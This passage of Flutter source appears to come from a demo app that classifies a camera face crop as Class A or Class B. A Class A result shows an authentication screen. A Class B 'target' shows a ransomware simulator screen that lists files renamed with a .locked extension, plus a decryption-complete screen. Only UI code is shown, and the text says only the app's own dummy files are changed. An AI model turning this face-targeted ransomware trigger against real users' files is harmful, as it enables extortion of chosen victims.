                padding: const EdgeInsets.fromLTRB(16, 0, 16, 16),
                child: Column(
                  children: [
                    Card(
                      child: Padding(
                        padding: const EdgeInsets.all(18),
                        child: Column(
                          crossAxisAlignment: CrossAxisAlignment.start,
                          children: [
                            Row(
                              children: [
                                const Icon(
                                  Icons.analytics_outlined,
                                  size: 20,
                                ),
                                const SizedBox(width: 8),
                                const Expanded(
                                  child: Text(
                                    'Recognition analysis',
                                    style: TextStyle(
                                      fontSize: 16,
                                      fontWeight: FontWeight.w700,
                                    ),
                                  ),
                                ),
                                Text(
                                  '$sampleCount / $minimumSamplesForDecision',
                                  style: TextStyle(
                                    color: Theme.of(context)
                                        .colorScheme
                                        .primary,
                                    fontWeight: FontWeight.w700,
                                  ),
                                ),
                              ],
                            ),
                            const SizedBox(height: 12),
                            ClipRRect(
                              borderRadius: BorderRadius.circular(8),
                              child: LinearProgressIndicator(
                                value: progress,
                                minHeight: 8,
                                backgroundColor:
                                Colors.white.withValues(alpha: 0.08),
                              ),
                            ),
                            const SizedBox(height: 8),
                            Text(
                              sampleCount < minimumSamplesForDecision
                                  ? 'Stabilizing predictions before making a decision...'
                                  : 'Decision threshold evaluation active',
                              style: TextStyle(
                                color: Colors.white.withValues(alpha: 0.65),
                                fontSize: 12,
                              ),
                            ),
                            if (_classAProbability != null &&
                                _classBProbability != null) ...[
                              const SizedBox(height: 18),
                              _ProbabilityRow(
                                label: 'Class A',
                                value: _classAProbability!,
                                threshold: classAThreshold,
                              ),
                              const SizedBox(height: 10),
                              _ProbabilityRow(
                                label: 'Class B',
                                value: _classBProbability!,
                                threshold: classBThreshold,
                              ),
                            ],
                          ],
                        ),
                      ),
                    ),
                    if (_croppedFaceBytes != null) ...[
                      const SizedBox(height: 10),
                      Card(
                        child: Padding(
                          padding: const EdgeInsets.all(14),
                          child: Row(
                            children: [
                              ClipRRect(
                                borderRadius: BorderRadius.circular(12),
                                child: Image.memory(
                                  _croppedFaceBytes!,
                                  width: 76,
                                  height: 76,
                                  fit: BoxFit.cover,
                                  gaplessPlayback: true,
                                ),
                              ),
                              const SizedBox(width: 14),
                              const Expanded(
                                child: Column(
                                  crossAxisAlignment:
                                  CrossAxisAlignment.start,
                                  children: [
                                    Text(
                                      'MODEL INPUT',
                                      style: TextStyle(
                                        fontSize: 12,
                                        fontWeight: FontWeight.w800,
                                        letterSpacing: 1,
                                      ),
                                    ),
                                    SizedBox(height: 4),
                                    Text(
                                      '224 × 224 RGB face crop',
                                      style: TextStyle(
                                        color: Colors.white60,
                                        fontSize: 12,
                                      ),
                                    ),
                                  ],
                                ),
                              ),
                            ],
                          ),
                        ),
                      ),
                    ],
                  ],
                ),
              ),
            ),
          ],
        ),
      ),
    );
  }

  @override
  void dispose() {
    _cameraController.stopImageStream().catchError((_) {});
    _cameraController.dispose();
    _faceDetector.close();
    _interpreter?.close();
    super.dispose();
  }
}


class DecryptionSuccessScreen extends StatelessWidget {
  final CameraDescription camera;
  final String timestamp;
  final int filesDecrypted;
  final int totalSize;

  const DecryptionSuccessScreen({
    super.key,
    required this.camera,
    required this.timestamp,
    this.filesDecrypted = 0,
    this.totalSize = 0,
  });

  void _backToScanning(BuildContext context) {
    Navigator.of(context, rootNavigator: true).pushReplacement(
      MaterialPageRoute(
        builder: (_) => FaceDetectionScreen(camera: camera),
      ),
    );
  }

  String _formatSize(int bytes) {
    if (bytes > 1048576) {
      return '${(bytes / 1048576).toStringAsFixed(1)} MB';
    } else if (bytes > 1024) {
      return '${(bytes / 1024).toStringAsFixed(1)} KB';
    } else {
      return '$bytes B';
    }
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: const Color(0xFF09090B),
      body: SafeArea(
        child: Center(
          child: Padding(
            padding: const EdgeInsets.all(28),
            child: Column(
              mainAxisAlignment: MainAxisAlignment.center,
              children: [
                Container(
                  width: 110,
                  height: 110,
                  decoration: BoxDecoration(
                    color: const Color(0xFF22C55E).withValues(alpha: 0.12),
                    shape: BoxShape.circle,
                    border: Border.all(
                      color: const Color(0xFF22C55E).withValues(alpha: 0.45),
                    ),
                  ),
                  child: const Icon(
                    Icons.check_circle_rounded,
                    color: Color(0xFF22C55E),
                    size: 64,
                  ),
                ),
                const SizedBox(height: 28),
                const Text(
                  'DECRYPTION\nCOMPLETE',
                  textAlign: TextAlign.center,
                  style: TextStyle(
                    fontSize: 28,
                    height: 1.15,
                    fontWeight: FontWeight.w800,
                    letterSpacing: 1,
                  ),
                ),
                const SizedBox(height: 14),
                Text(
                  'All files have been successfully restored',
                  style: TextStyle(
                    color: Colors.white.withValues(alpha: 0.65),
                    fontSize: 15,
                  ),
                ),
                const SizedBox(height: 22),
                Card(
                  child: Padding(
                    padding: const EdgeInsets.all(16),
                    child: Column(
                      children: [
                        Row(
                          mainAxisAlignment: MainAxisAlignment.center,
                          children: [
                            const Icon(Icons.folder_open, size: 18),
                            const SizedBox(width: 8),
                            Text(
                              '$filesDecrypted files restored',
                              style: const TextStyle(fontSize: 14),
                            ),
                            const SizedBox(width: 16),
                            const Icon(Icons.data_usage, size: 18),
                            const SizedBox(width: 8),
                            Text(
                              _formatSize(totalSize),
                              style: const TextStyle(fontSize: 14),
                            ),
                          ],
                        ),
                        const SizedBox(height: 8),
                        Row(
                          mainAxisAlignment: MainAxisAlignment.center,
                          children: [
                            const Icon(Icons.schedule, size: 16),
                            const SizedBox(width: 8),
                            Text(
                              timestamp,
                              style: TextStyle(
                                fontSize: 12,
                                color: Colors.white.withValues(alpha: 0.6),
                              ),
                            ),
                          ],
                        ),
                      ],
                    ),
                  ),
                ),
                const SizedBox(height: 36),
                SizedBox(
                  width: double.infinity,
                  child: FilledButton.icon(
                    onPressed: () => _backToScanning(context),
                    icon: const Icon(Icons.camera_alt_outlined),
                    label: const Text('BACK TO SCANNING'),
                    style: FilledButton.styleFrom(
                      padding: const EdgeInsets.symmetric(vertical: 16),
                    ),
                  ),
                ),
              ],
            ),
          ),
        ),
      ),
    );
  }
}


class _StatusPill extends StatelessWidget {
  final IconData icon;
  final String text;
  final bool active;

  const _StatusPill({
    required this.icon,
    required this.text,
    required this.active,
  });

  @override
  Widget build(BuildContext context) {
    return Container(
      padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 8),
      decoration: BoxDecoration(
        color: Colors.black.withValues(alpha: 0.58),
        borderRadius: BorderRadius.circular(30),
        border: Border.all(
          color: active
              ? const Color(0xFF22C55E).withValues(alpha: 0.65)
              : Colors.white.withValues(alpha: 0.18),
        ),
      ),
      child: Row(
        mainAxisSize: MainAxisSize.min,
        children: [
          Icon(
            icon,
            size: 16,
            color: active ? const Color(0xFF22C55E) : Colors.white70,
          ),
          const SizedBox(width: 7),
          Text(
            text,
            style: const TextStyle(
              fontSize: 11,
              fontWeight: FontWeight.w800,
              letterSpacing: 0.8,
            ),
          ),
        ],
      ),
    );
  }
}

class _ProbabilityRow extends StatelessWidget {
  final String label;
  final double value;
  final double threshold;

  const _ProbabilityRow({
    required this.label,
    required this.value,
    required this.threshold,
  });

  @override
  Widget build(BuildContext context) {
    final percentage = (value * 100).clamp(0.0, 100.0);
    final thresholdPercentage = threshold * 100;

    return Column(
      children: [
        Row(
          children: [
            SizedBox(
              width: 62,
              child: Text(
                label,
                style: const TextStyle(
                  fontSize: 13,
                  fontWeight: FontWeight.w600,
                ),
              ),
            ),
            Expanded(
              child: ClipRRect(
                borderRadius: BorderRadius.circular(6),
                child: LinearProgressIndicator(
                  value: value.clamp(0.0, 1.0),
                  minHeight: 7,
                  backgroundColor: Colors.white.withValues(alpha: 0.07),
                ),
              ),
            ),
            const SizedBox(width: 10),
            SizedBox(
              width: 52,
              child: Text(
                '${percentage.toStringAsFixed(1)}%',
                textAlign: TextAlign.right,
                style: const TextStyle(
                  fontSize: 12,
                  fontWeight: FontWeight.w700,
                ),
              ),
            ),
          ],
        ),
        const SizedBox(height: 4),
        Align(
          alignment: Alignment.centerRight,
          child: Text(
            'threshold ${thresholdPercentage.toStringAsFixed(0)}%',
            style: TextStyle(
              fontSize: 10,
              color: Colors.white.withValues(alpha: 0.42),
            ),
          ),
        ),
      ],
    );
  }
}

class _ScannerCorners extends StatelessWidget {
  const _ScannerCorners();

  @override
  Widget build(BuildContext context) {
    return IgnorePointer(
      child: Padding(
        padding: const EdgeInsets.all(42),
        child: CustomPaint(
          painter: _ScannerCornerPainter(),
        ),
      ),
    );
  }
}

class _ScannerCornerPainter extends CustomPainter {
  @override
  void paint(Canvas canvas, Size size) {
    final paint = Paint()
      ..color = Colors.white.withValues(alpha: 0.75)
      ..strokeWidth = 3
      ..style = PaintingStyle.stroke
      ..strokeCap = StrokeCap.round;

    const length = 28.0;

    final paths = <Path>[
      Path()
        ..moveTo(0, length)
        ..lineTo(0, 0)
        ..lineTo(length, 0),
      Path()
        ..moveTo(size.width - length, 0)
        ..lineTo(size.width, 0)
        ..lineTo(size.width, length),
      Path()
        ..moveTo(0, size.height - length)
        ..lineTo(0, size.height)
        ..lineTo(length, size.height),
      Path()
        ..moveTo(size.width - length, size.height)
        ..lineTo(size.width, size.height)
        ..lineTo(size.width, size.height - length),
    ];

    for (final path in paths) {
      canvas.drawPath(path, paint);
    }
  }

  @override
  bool shouldRepaint(covariant CustomPainter oldDelegate) => false;
}

class AuthenticationSuccessScreen extends StatelessWidget {
  final CameraDescription camera;
  final String timestamp;

  const AuthenticationSuccessScreen({
    super.key,
    required this.camera,
    required this.timestamp,
  });

  void _backToScanning(BuildContext context) {
    Navigator.of(context, rootNavigator: true).pushReplacement(
      MaterialPageRoute(
        builder: (_) => FaceDetectionScreen(camera: camera),
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: const Color(0xFF09090B),
      body: SafeArea(
        child: Center(
          child: Padding(
            padding: const EdgeInsets.all(28),
            child: Column(
              mainAxisAlignment: MainAxisAlignment.center,
              children: [
                Container(
                  width: 110,
                  height: 110,
                  decoration: BoxDecoration(
                    color: const Color(0xFF22C55E).withValues(alpha: 0.12),
                    shape: BoxShape.circle,
                    border: Border.all(
                      color: const Color(0xFF22C55E).withValues(alpha: 0.45),
                    ),
                  ),
                  child: const Icon(
                    Icons.verified_rounded,
                    color: Color(0xFF22C55E),
                    size: 64,
                  ),
                ),
                const SizedBox(height: 28),
                const Text(
                  'AUTHENTICATION\nSUCCESSFUL',
                  textAlign: TextAlign.center,
                  style: TextStyle(
                    fontSize: 28,
                    height: 1.15,
                    fontWeight: FontWeight.w800,
                    letterSpacing: 1,
                  ),
                ),
                const SizedBox(height: 14),
                Text(
                  'Class A user recognized',
                  style: TextStyle(
                    color: Colors.white.withValues(alpha: 0.65),
                    fontSize: 15,
                  ),
                ),
                const SizedBox(height: 22),
                Card(
                  child: Padding(
                    padding: const EdgeInsets.symmetric(
                      horizontal: 20,
                      vertical: 14,
                    ),
                    child: Row(
                      mainAxisSize: MainAxisSize.min,
                      children: [
                        const Icon(Icons.schedule, size: 18),
                        const SizedBox(width: 10),
                        Text(
                          timestamp,
                          style: const TextStyle(fontSize: 13),
                        ),
                      ],
                    ),
                  ),
                ),
                const SizedBox(height: 36),
                SizedBox(
                  width: double.infinity,
                  child: FilledButton.icon(
                    onPressed: () => _backToScanning(context),
                    icon: const Icon(Icons.camera_alt_outlined),
                    label: const Text('BACK TO SCANNING'),
                    style: FilledButton.styleFrom(
                      padding: const EdgeInsets.symmetric(vertical: 16),
                    ),
                  ),
                ),
              ],
            ),
          ),
        ),
      ),
    );
  }
}

class RansomwareSimulationScreen extends StatelessWidget {
  final Map<String, dynamic> result;
  final CameraDescription camera;

  const RansomwareSimulationScreen({
    super.key,
    required this.result,
    required this.camera,
  });

  void _backToScanning(BuildContext context) {
    Navigator.of(context, rootNavigator: true).pushReplacement(
      MaterialPageRoute(
        builder: (_) => FaceDetectionScreen(camera: camera),
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    final success = result['success'] == true;

    return Scaffold(
      backgroundColor: const Color(0xFF07070A),
      body: SafeArea(
        child: LayoutBuilder(
          builder: (context, constraints) {
            return SingleChildScrollView(
              physics: const BouncingScrollPhysics(),
              padding: const EdgeInsets.fromLTRB(24, 24, 24, 24),
              child: ConstrainedBox(
                constraints: BoxConstraints(
                  minHeight: constraints.maxHeight - 48,
                ),
                child: IntrinsicHeight(
                  child: Column(
                    mainAxisAlignment: MainAxisAlignment.center,
                    crossAxisAlignment: CrossAxisAlignment.stretch,
                    children: [
                      Container(
                        padding: const EdgeInsets.all(22),
                        decoration: BoxDecoration(
                          color: const Color(0xFF120A0D),
                          borderRadius: BorderRadius.circular(24),
                          border: Border.all(
                            color: Colors.redAccent.withOpacity(0.45),
                          ),
                          boxShadow: [
                            BoxShadow(
                              color: Colors.redAccent.withOpacity(0.10),
                              blurRadius: 28,
                              spreadRadius: 2,
                            ),
                          ],
                        ),
                        child: Column(
                          children: [
                            Container(
                              width: 76,
                              height: 76,
                              decoration: BoxDecoration(
                                shape: BoxShape.circle,
                                color: Colors.redAccent.withOpacity(0.12),
                                border: Border.all(
                                  color: Colors.redAccent.withOpacity(0.45),
                                ),
                              ),
                              child: const Icon(
                                Icons.lock_rounded,
                                color: Colors.redAccent,
                                size: 42,
                              ),
                            ),
                            const SizedBox(height: 18),
                            const Text(
                              'RANSOMWARE SIMULATOR',
                              textAlign: TextAlign.center,
                              style: TextStyle(
                                color: Colors.redAccent,
                                fontSize: 25,
                                fontWeight: FontWeight.w800,
                                letterSpacing: 1.1,
                              ),
                            ),
                            const SizedBox(height: 14),
                            Container(
                              padding: const EdgeInsets.symmetric(
                                horizontal: 12,
                                vertical: 7,
                              ),
                              decoration: BoxDecoration(
                                color: Colors.redAccent.withOpacity(0.10),
                                borderRadius: BorderRadius.circular(20),
                              ),
                              child: Text(
                                success
                                    ? 'CLASS B TARGET IDENTIFIED'
                                    : 'SIMULATION ERROR',
                                textAlign: TextAlign.center,
                                style: const TextStyle(
                                  color: Colors.redAccent,
                                  fontWeight: FontWeight.bold,
                                  fontSize: 12,
                                  letterSpacing: 1,
                                ),
                              ),
                            ),
                            const SizedBox(height: 18),
                            Text(
                              success
                                  ? 'Files have been "encrypted" for demonstration'
                                  : 'Class B target identified, but the controlled simulation failed.',
                              textAlign: TextAlign.center,
                              style: const TextStyle(
                                color: Colors.white,
                                fontSize: 17,
                                height: 1.45,
                                fontWeight: FontWeight.w500,
                              ),
                            ),
                            if (!success) ...[
                              const SizedBox(height: 12),
                              Text(
                                '${result['error']}',
                                textAlign: TextAlign.center,
                                style: const TextStyle(
                                  color: Colors.white60,
                                  fontSize: 13,
                                  height: 1.4,
                                ),
                              ),
                            ],
                          ],
                        ),
                      ),
                      const SizedBox(height: 16),
                      if (success)
                        Container(
                          padding: const EdgeInsets.all(18),
                          decoration: BoxDecoration(
                            color: const Color(0xFF111217),
                            borderRadius: BorderRadius.circular(18),
                            border: Border.all(
                              color: Colors.white.withOpacity(0.10),
                            ),
                          ),
                          child: Column(
                            crossAxisAlignment: CrossAxisAlignment.start,
                            children: [
                              const Row(
                                children: [
                                  Icon(
                                    Icons.check_circle_outline,
                                    color: Colors.greenAccent,
                                    size: 21,
                                  ),
                                  SizedBox(width: 9),
                                  Text(
                                    'SIMULATION COMPLETED',
                                    style: TextStyle(
                                      color: Colors.greenAccent,
                                      fontWeight: FontWeight.bold,
                                      fontSize: 13,
                                      letterSpacing: 0.7,
                                    ),
                                  ),
                                ],
                              ),
                              const SizedBox(height: 14),
                              Container(
                                padding: const EdgeInsets.all(12),
                                decoration: BoxDecoration(
                                  color: Colors.white.withOpacity(0.05),
                                  borderRadius: BorderRadius.circular(12),
                                  border: Border.all(
                                    color: Colors.white.withOpacity(0.10),
                                  ),
                                ),
                                child: Column(
                                  crossAxisAlignment: CrossAxisAlignment.start,
                                  children: [
                                    const Text(
                                      '📊 BEFORE vs AFTER',
                                      style: TextStyle(
                                        color: Colors.white70,
                                        fontWeight: FontWeight.bold,
                                        fontSize: 13,
                                      ),
                                    ),
                                    const SizedBox(height: 8),
                                    Row(
                                      children: [
                                        Expanded(
                                          child: Column(
                                            crossAxisAlignment: CrossAxisAlignment.start,
                                            children: const [
                                              Text('✅ BEFORE:', style: TextStyle(color: Colors.green, fontSize: 12)),
                                              SizedBox(height: 4),
                                              Text('📄 document_1.txt', style: TextStyle(color: Colors.white70, fontSize: 11)),
                                              Text('📄 photo_1.jpg', style: TextStyle(color: Colors.white70, fontSize: 11)),
                                              Text('📄 report.pdf', style: TextStyle(color: Colors.white70, fontSize: 11)),
                                              Text('📄 presentation.pptx', style: TextStyle(color: Colors.white70, fontSize: 11)),
                                              Text('📄 data_export.csv', style: TextStyle(color: Colors.white70, fontSize: 11)),
                                            ],
                                          ),
                                        ),
                                        const SizedBox(width: 16),
                                        Expanded(
                                          child: Column(
                                            crossAxisAlignment: CrossAxisAlignment.start,
                                            children: const [
                                              Text('🔒 AFTER:', style: TextStyle(color: Colors.red, fontSize: 12)),
                                              SizedBox(height: 4),
                                              Text('🔒 document_1.txt.locked', style: TextStyle(color: Colors.redAccent, fontSize: 11)),
                                              Text('🔒 photo_1.jpg.locked', style: TextStyle(color: Colors.redAccent, fontSize: 11)),
                                              Text('🔒 report.pdf.locked', style: TextStyle(color: Colors.redAccent, fontSize: 11)),
                                              Text('🔒 presentation.pptx.locked', style: TextStyle(color: Colors.redAccent, fontSize: 11)),
                                              Text('🔒 data_export.csv.locked', style: TextStyle(color: Colors.redAccent, fontSize: 11)),
                                            ],
                                          ),
                                        ),
                                      ],
                                    ),
                                  ],
                                ),
                              ),
                              const SizedBox(height: 14),
                              const Text(
                                'Only dummy files created by this app were transformed. '
                                    'No host or unrelated Android files were modified.',
                                style: TextStyle(
                                  color: Colors.white70,
                                  fontSize: 14,
                                  height: 1.45,
                                ),
                              ),
                              const SizedBox(height: 14),
                              const Divider(color: Colors.white12),
                              const SizedBox(height: 12),
                              const Text(
                                '📄 MANIFEST LOCATION',
                                style: TextStyle(
                                  color: Colors.white54,
                                  fontSize: 11,
                                  fontWeight: FontWeight.bold,
                                  letterSpacing: 1.2,
                                ),
                              ),
                              const SizedBox(height: 6),
                              SelectableText(
                                '${result['manifest']}',
                                style: const TextStyle(
                                  color: Colors.white,
                                  fontSize: 12,
                                  height: 1.35,
                                ),
                              ),
                              const SizedBox(height: 14),
                              const Text(
                                '📂 DEMO DIRECTORY',
                                style: TextStyle(
                                  color: Colors.white54,
                                  fontSize: 11,
                                  fontWeight: FontWeight.bold,
                                  letterSpacing: 1.2,
                                ),
                              ),
                              const SizedBox(height: 6),
                              SelectableText(
                                '${result['directory']}',
                                style: const TextStyle(
                                  color: Colors.white,
                                  fontSize: 12,
                                  height: 1.35,
                                ),
                              ),
                              const SizedBox(height: 14),
                              const Text(
                                'ℹ️ Android app-private filesystem is not exposed '
                                    'through the normal user file browser.',
                                style: TextStyle(
                                  color: Colors.white54,
                                  fontSize: 12,
                                  height: 1.4,
                                ),
                              ),
                            ],
                          ),
                        ),
                      const Spacer(),
                      const SizedBox(height: 22),
                      SizedBox(
                        height: 52,
                        child: FilledButton.icon(
                          onPressed: () => _backToScanning(context),
                          icon: const Icon(Icons.camera_alt_outlined),
                          label: const Text(
                            'BACK TO SCANNING',
                            style: TextStyle(
                              fontWeight: FontWeight.bold,
                              letterSpacing: 0.5,
                            ),
                          ),
                          style: FilledButton.styleFrom(
                            foregroundColor: Colors.black,
                            backgroundColor: Colors.white,
                            shape: RoundedRectangleBorder(
                              borderRadius: BorderRadius.circular(16),
                            ),
                          ),
                        ),
                      ),
                    ],
                  ),
                ),
              ),
            );
          },
        ),
      ),
    );
  }
}
